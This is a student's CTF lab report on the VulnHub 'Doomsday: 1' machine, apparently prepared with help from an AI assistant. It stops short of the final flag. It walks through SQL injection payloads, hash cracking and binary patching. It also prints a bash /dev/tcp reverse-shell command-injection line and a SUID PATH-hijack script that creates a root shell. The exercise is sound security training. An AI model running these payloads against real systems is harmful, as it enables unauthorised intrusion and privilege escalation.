# Doomsday: 1 — VulnHub CTF Lab Report

**Name:** Siti Nurzulyana Binti Yusree
**ID:** 2215125509
**Class:** L01-B04

**Lab:** [Doomsday: 1](https://www.vulnhub.com/entry/doomsday-1,413/) (VulnHub, by c0rruptedb1t)
**Attacker machine:** Kali Linux (host-only IP `192.168.56.102`)
**Targets:** `192.168.56.105` (Doomsday Control) and `192.168.56.107` (Doomsday Device)
**Objective:** Stop the Stheno Corporation's doomsday device and retrieve the flag from `http://192.168.56.105/flag.php`

> **Note on process:** This engagement was carried out hands-on in VirtualBox against the two lab VMs, with Claude (an AI assistant) used as a step-by-step technical guide/second pair of eyes for reconnaissance, reverse engineering and exploit-chain planning. Every command shown below was actually typed/pasted and executed by me in my own terminal; the screenshots are my own, unedited, terminal captures from the session.

---

## 1. Environment Setup

- VirtualBox host-only network `192.168.56.1/24`.
- Kali Linux VM with interfaces on NAT (`10.0.2.15`), host-only (`192.168.56.102`), and Docker (`172.17.0.1`).
- Both `Doomsday-Control` (`.105`) and `Doomsday-Device` (`.107`) VMs powered on simultaneously, as required by the lab description.
- SSH from a Windows Terminal session into Kali (`ssh kali@192.168.56.102`) was used for a stable working shell once the VirtualBox clipboard proved unreliable.

## 2. Reconnaissance

Initial scanning of the host-only subnet identified the two targets. On `192.168.56.105` ("stheno"), the following services were found open:

| Port | Service |
|------|---------|
| 22   | SSH (OpenSSH) |
| 80   | Apache2 / PHP web app |
| 110  | POP3 (custom Python mail service) |
| 30109 | "Stheno Dev Tool" custom TCP service |
| 3306 | MariaDB (local only, via phpMyAdmin) |

`192.168.56.107` ("Doomsday Device") was **firewalled from Kali directly** (all ports filtered) but reachable **from `.105`**, where only FTP (21, vsftpd 3.0.3) and HTTP (80) were open. This matches the lab's own description: *"Do not worry if you cannot reach 192.168.56.107 from the host pc this is intended."*

![VirtualBox running both the Doomsday-Control and Kali VMs](screenshots/31_virtualbox_kali_vm_window.png)
*The Kali attacker VM, running alongside the Doomsday-Control target in VirtualBox.*

## 3. Web Application — Login Bypass & Database Dump

The web login on `.105` presented a login form branded with the Stheno Corporation's logo:

![Stheno Corporation login portal with Gorgon/snake-head logo](screenshots/22_stheno_login_snake_logo.png)
*The "Stheno Corporation Login Portal" — rejecting a plain `test`/`test` login attempt.*

The login was vulnerable to a classic SQL-injection authentication bypass:

![SQL injection via UNION SELECT reveals Administrator account type](screenshots/23_sqli_union_select_admin.png)
*`x' UNION SELECT 1 -- -` returns data as "Account Type: Administrator".*

Enumerating the database schema through the same injection point revealed the structure of the `users` table:

![SQLi column enumeration via information_schema.columns](screenshots/24_sqli_column_enum_users_table.png)
*`UNION SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='users'` discloses the column list: `username, password, accountType, email`.*

Dumping the backend MariaDB database (via phpMyAdmin, reached using recovered database credentials `admin` / `WAhYfKJYe4xHk58MvRBhUGtcL2a5sq`) confirmed direct SQL access, including reading arbitrary server files via `LOAD_FILE()`:

![phpMyAdmin session reading a local file via LOAD_FILE()](screenshots/29_phpmyadmin_load_file_query.png)
*`SELECT CAST(LOAD_FILE('/etc/apache2/sites-enabled/000-default.conf') AS CHAR)` executed directly from phpMyAdmin's SQL tab.*

The dumped password hashes were cracked offline with John the Ripper:

![John the Ripper cracks the dumped password hashes](screenshots/25_hashcat_john_cracked_dexter.png)
*`john --format=raw-md5 --wordlist=rockyou.txt hashes.txt` recovers the password **dexter** for user **robert**.*

Valid web/mail credentials were now in hand:

- **robert : dexter**

These credentials were first tried directly over SSH:

![SSH login attempt against .105 using the recovered robert credentials](screenshots/26_ssh_attempt_robert_creds.png)

## 4. POP3 Mailbox Enumeration

Using `robert`'s credentials against the custom POP3 service on port 110, 8 messages were retrieved. The service's own source (recovered later, in §10, as root) confirms the mailbox content exactly:

![POP3 service source showing all 8 messages and credentials](screenshots/18_message_service_full_source_creds.png)
*`/etc/ctf/message_service.py` — the 8 stored messages, including the door code, temporary password and zip password below.*

Key intelligence recovered from the mailbox:

- A physical **door code: `7589`**
- A **temporary dev-portal password: `E3!fBv$3`**
- A **zip password: `5Ve4QVgqrtmCbBfwWDh6QyTz3baLf6`** for a developer package
- A message from "ella" to "robert" stating she had sent a copy of the **Main Controller source code** as a hidden attachment — this became important later (see §8).

## 5. The "Stheno Dev Tool" — Reverse Engineering & Patching

Unzipping the developer package (using the zip password recovered from the mailbox) revealed a project archive containing document pages, a video file, and the `SthenoDevTool` client binary itself:

![Doomsday package contents: Project Atlas PDF pages, STHENODEV.mp4, SthenoDevTool](screenshots/27_doomsday_package_file_listing.png)

Port 30109 ran a custom binary protocol server pairing with that client. An initial raw connection attempt showed the server immediately rejecting the client as outdated:

![Early raw nc probe of port 30109 returns "Verison Out Of Date"](screenshots/28_sthenodevtool_client_connect_attempt.png)

The client enforced an artificial `exit(241)` after sending its version handshake and actively closed sockets to frustrate interactive use.

Using `objdump`/`strace`, three small patches were applied to the client binary (`SthenoPatched`):

1. Re-enable the `ClientConnect` call.
2. NOP out the forced-exit check after the version handshake.
3. NOP out the `close()` call in the receive thread.

This produced a working client (`./SthenoPatched -c 192.168.56.105`) that completed the `[4.3.01]` handshake successfully.

## 6. Dev-Tool Account Creation — Logic Bug in Approval Check

Reverse engineering the server binary's account/approval logic revealed:

- Accounts are stored as `name:password+0` (the server always appends `+0` on save).
- The **login check** matches the username exactly, but takes the **password as everything after the first `:` up to the first `+`**.
- The **approval check** (`isApproved`) finds the *first stored username that is a substring* of the supplied username, and approves if the character right after that first `+` is `"1"`.

**Exploit:** registering a username containing a literal `+`, e.g. `zq+1`, with password `pw` causes the server to store `zq+1:pw+0+0`. Logging in with username `zq+1` and password `pw+0+0` (everything after the first `:`) satisfies both checks and is treated as an *approved* account with Shell Access — without any legitimate admin approval.

![Account-creation/approval exploit attempts against the dev tool, including the DEV SHELL HELP menu](screenshots/30_devtool_account_creation_exploit.png)
*Iterating through account creation, login and approval edge cases — surfacing the "Shell Access" menu and the dev tool's internal debug/crash banner.*

## 7. Command Injection → Reverse Shell

The in-app "Shell Access" feature ran user input through both `popen()` and `system()` with no metacharacter filtering (only the literal substrings `help`, `list`, `exit`, `4.3.01` were blocked). This allowed direct command injection, e.g.:

```
ls; bash -c 'bash -i >& /dev/tcp/192.168.56.102/4444 0>&1'
```

against a Kali listener (`nc -lvnp 4444`), yielding an interactive reverse shell as the low-privileged user **`developer`** in `/home/developer/sandbox`.

## 8. Pivoting via `.107` and a Hidden PGP-Encrypted "Photo"

From the `developer` shell, `.107` was confirmed reachable only on FTP (21) and HTTP (80):

![FTP banner on .107 and the decoy web page](screenshots/01_ftp_banner_and_decoy_page.png)
*vsFTPd 3.0.3 banner on `.107`, and the decoy "small secret flag" page served on its web root.*

![Anonymous FTP login rejected](screenshots/02_ftp_anonymous_login_failed.png)
*Anonymous FTP login attempt against `.107` — rejected (`530 Login incorrect`).*

Grepping for credential-related keywords across readable files on `.105` turned up only the mail service source:

![grep hit on message_service.py](screenshots/03_message_service_grep_hit.png)

A file at `/home/stheno/Pictures/family.jpg` — world-readable — turned out, via `file`, to **not be a JPEG at all** but PGP-encrypted data:

![stheno's home directory listing showing the hidden key and the fake photo](screenshots/04_stheno_home_dir_listing.png)

![family.jpg identified as PGP-encrypted data](screenshots/05_family_jpg_pgp_filetype.png)

A companion file `.hidden.key` in the same folder was an **OpenPGP private key** belonging to *"Darrell Vogel"*. Decrypting `family.jpg` with that key (no passphrase required) revealed it was really the **source code of the ICBM Main Controller (`MC.cpp`)** — explaining the sensor/request-file protocol the real controller uses (`ICBM/LAUNCHFLAG`, `ICBM/FLIGHTPLAN`, `ICBM/THURST`, tilt axes, etc.).

While probing `.107`'s web server, an open directory listing at `/flag/` was found, containing both `flag.html` and an older `flag.html.bak`:

![/flag/ directory listing on .107](screenshots/06_flag_directory_listing.png)

Both files proved to contain the identical, unhelpful placeholder message:

![flag.html and flag.html.bak are byte-identical](screenshots/07_flag_html_vs_bak_identical.png)
*Both read: "CTF has not been completed yet, keep going and check back here later."*

## 9. Local Privilege Escalation — SUID Binary PATH Hijack

Inside `developer`'s own sandbox (`~/sandbox/bin/`), a custom tool **`codesigner`** was found to be **SUID root**:

![codesigner discovered as a SUID-root binary](screenshots/08_codesigner_suid_discovery.png)
*`-rwsr-sr-x 1 root root ... codesigner` — SUID and SGID both set to root.*

Its error-handling path shelled out to external commands (`date`, `echo`) **without an absolute path**, trusting the caller's `$PATH`.

**Exploit:**

```bash
mkdir -p /tmp/.evil
cat > /tmp/.evil/date << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
chmod +x /tmp/.evil/date
export PATH=/tmp/.evil:$PATH
bin/codesigner /tmp/test.txt
```

Because `codesigner` runs as root and resolves `date` via `$PATH`, it executed the attacker-controlled script instead of `/bin/date`, copying `/bin/bash` into a new **SUID-root shell**:

![PATH hijack produces a SUID-root /tmp/rootbash](screenshots/09_path_hijack_exploit_result.png)

```
/tmp/rootbash -p
id
```

![id confirms euid=0(root)](screenshots/10_root_shell_confirmed.png)
*`uid=1001(developer) gid=1001(developer) euid=0(root)` — **full root access on `192.168.56.105` obtained.***

## 10. Post-Root Enumeration

With root access, further artefacts were recovered. The protected source files in `/home/stheno/src/system/` turned out to be opaque, high-entropy binary data rather than plaintext:

![DC.cpp identified only as generic "data", not source code](screenshots/11_dc_cpp_encrypted_data_type.png)

A second PGP key was found at `/root/Documents/software.key` (user ID `Admin <admin@stheno.org>`) — the key `codesigner`'s *intended* (currently-disabled) signing feature would have used:

![root's Documents folder containing software.key](screenshots/12_root_documents_software_key.png)

![software.key identified as an OpenPGP Secret Key](screenshots/13_software_key_pgp_filetype.png)

After correcting a `GNUPGHOME` ownership issue (GnuPG silently drops SUID-derived root privileges for its own safety), the key imported cleanly:

![gpg successfully imports the Admin PGP key](screenshots/14_gpg_import_admin_key_success.png)

However, attempting to decrypt `DC.cpp` / `ICBM.cpp` with this key failed — the files do not parse as valid OpenPGP data at all, meaning they use either a different key or a non-PGP encryption/obfuscation scheme:

![gpg fails to decrypt DC.cpp / ICBM.cpp — not valid OpenPGP data](screenshots/15_dc_icbm_decrypt_failed_not_pgp.png)

A manual `strings` pass over `DC.cpp` confirmed it is genuinely high-entropy encrypted data, not merely a binary header wrapped around readable source:

![strings on DC.cpp returns only garbage](screenshots/21_dc_cpp_strings_pure_garbage.png)

Checking `stheno`'s hashed SSH `known_hosts` file against `192.168.56.107` confirmed that account had, at some point, SSH'd directly into the Device VM:

![ssh-keygen confirms a known_hosts entry for 192.168.56.107](screenshots/16_stheno_known_hosts_ssh_to_107.png)

…however, port 22 on `.107` currently actively refuses connections (service not running / disabled):

![Connection refused probing port 22 on .107](screenshots/17_port22_closed_on_107.png)

A curated list of every credential recovered during this engagement (`robert`/`dexter`, DB creds, mail/zip passwords, common defaults, etc.) was tried against `.107`'s FTP service; none succeeded. A full listening-port audit of `.105` itself (`ss -tlnp`) also turned up no hidden service for device communication:

![All tried FTP credentials rejected on .107](screenshots/19_ftp_credential_reuse_failed.png)

![Full listening-port audit of .105](screenshots/20_port_listing_ss_tlnp.png)

## 11. Current Status / Outstanding Work

- ✅ Full compromise (root) of `192.168.56.105`, the Doomsday **Control** server.
- ✅ Recovered and understood the Main Controller's launch-sequencing logic (`MC.cpp`).
- ⏳ **Not yet completed:** actually *disabling* the doomsday device on `192.168.56.107` (the "Device" VM) and retrieving the final flag from `http://192.168.56.105/flag.php`. At the time of writing:
  - FTP on `.107` rejects anonymous login and every credential tried so far.
  - SSH on `.107` is closed (connection refused), despite historical evidence it was once used.
  - `DC.cpp` / `ICBM.cpp` remain encrypted with an unidentified scheme.
  - No public write-up for this specific VulnHub box could be located to cross-check the final steps.

This report documents the verified, reproducible chain up to root-on-`.105`; the final device-disable step is an open item for further work.

## 12. Tools Used

`nmap`, manual SQLi, `hashcat`/`John the Ripper`, `objdump`, `strace`, `xxd`, binary patching via `sed`, `nc`, `gpg`, `python3`, VirtualBox, Windows Terminal + SSH.
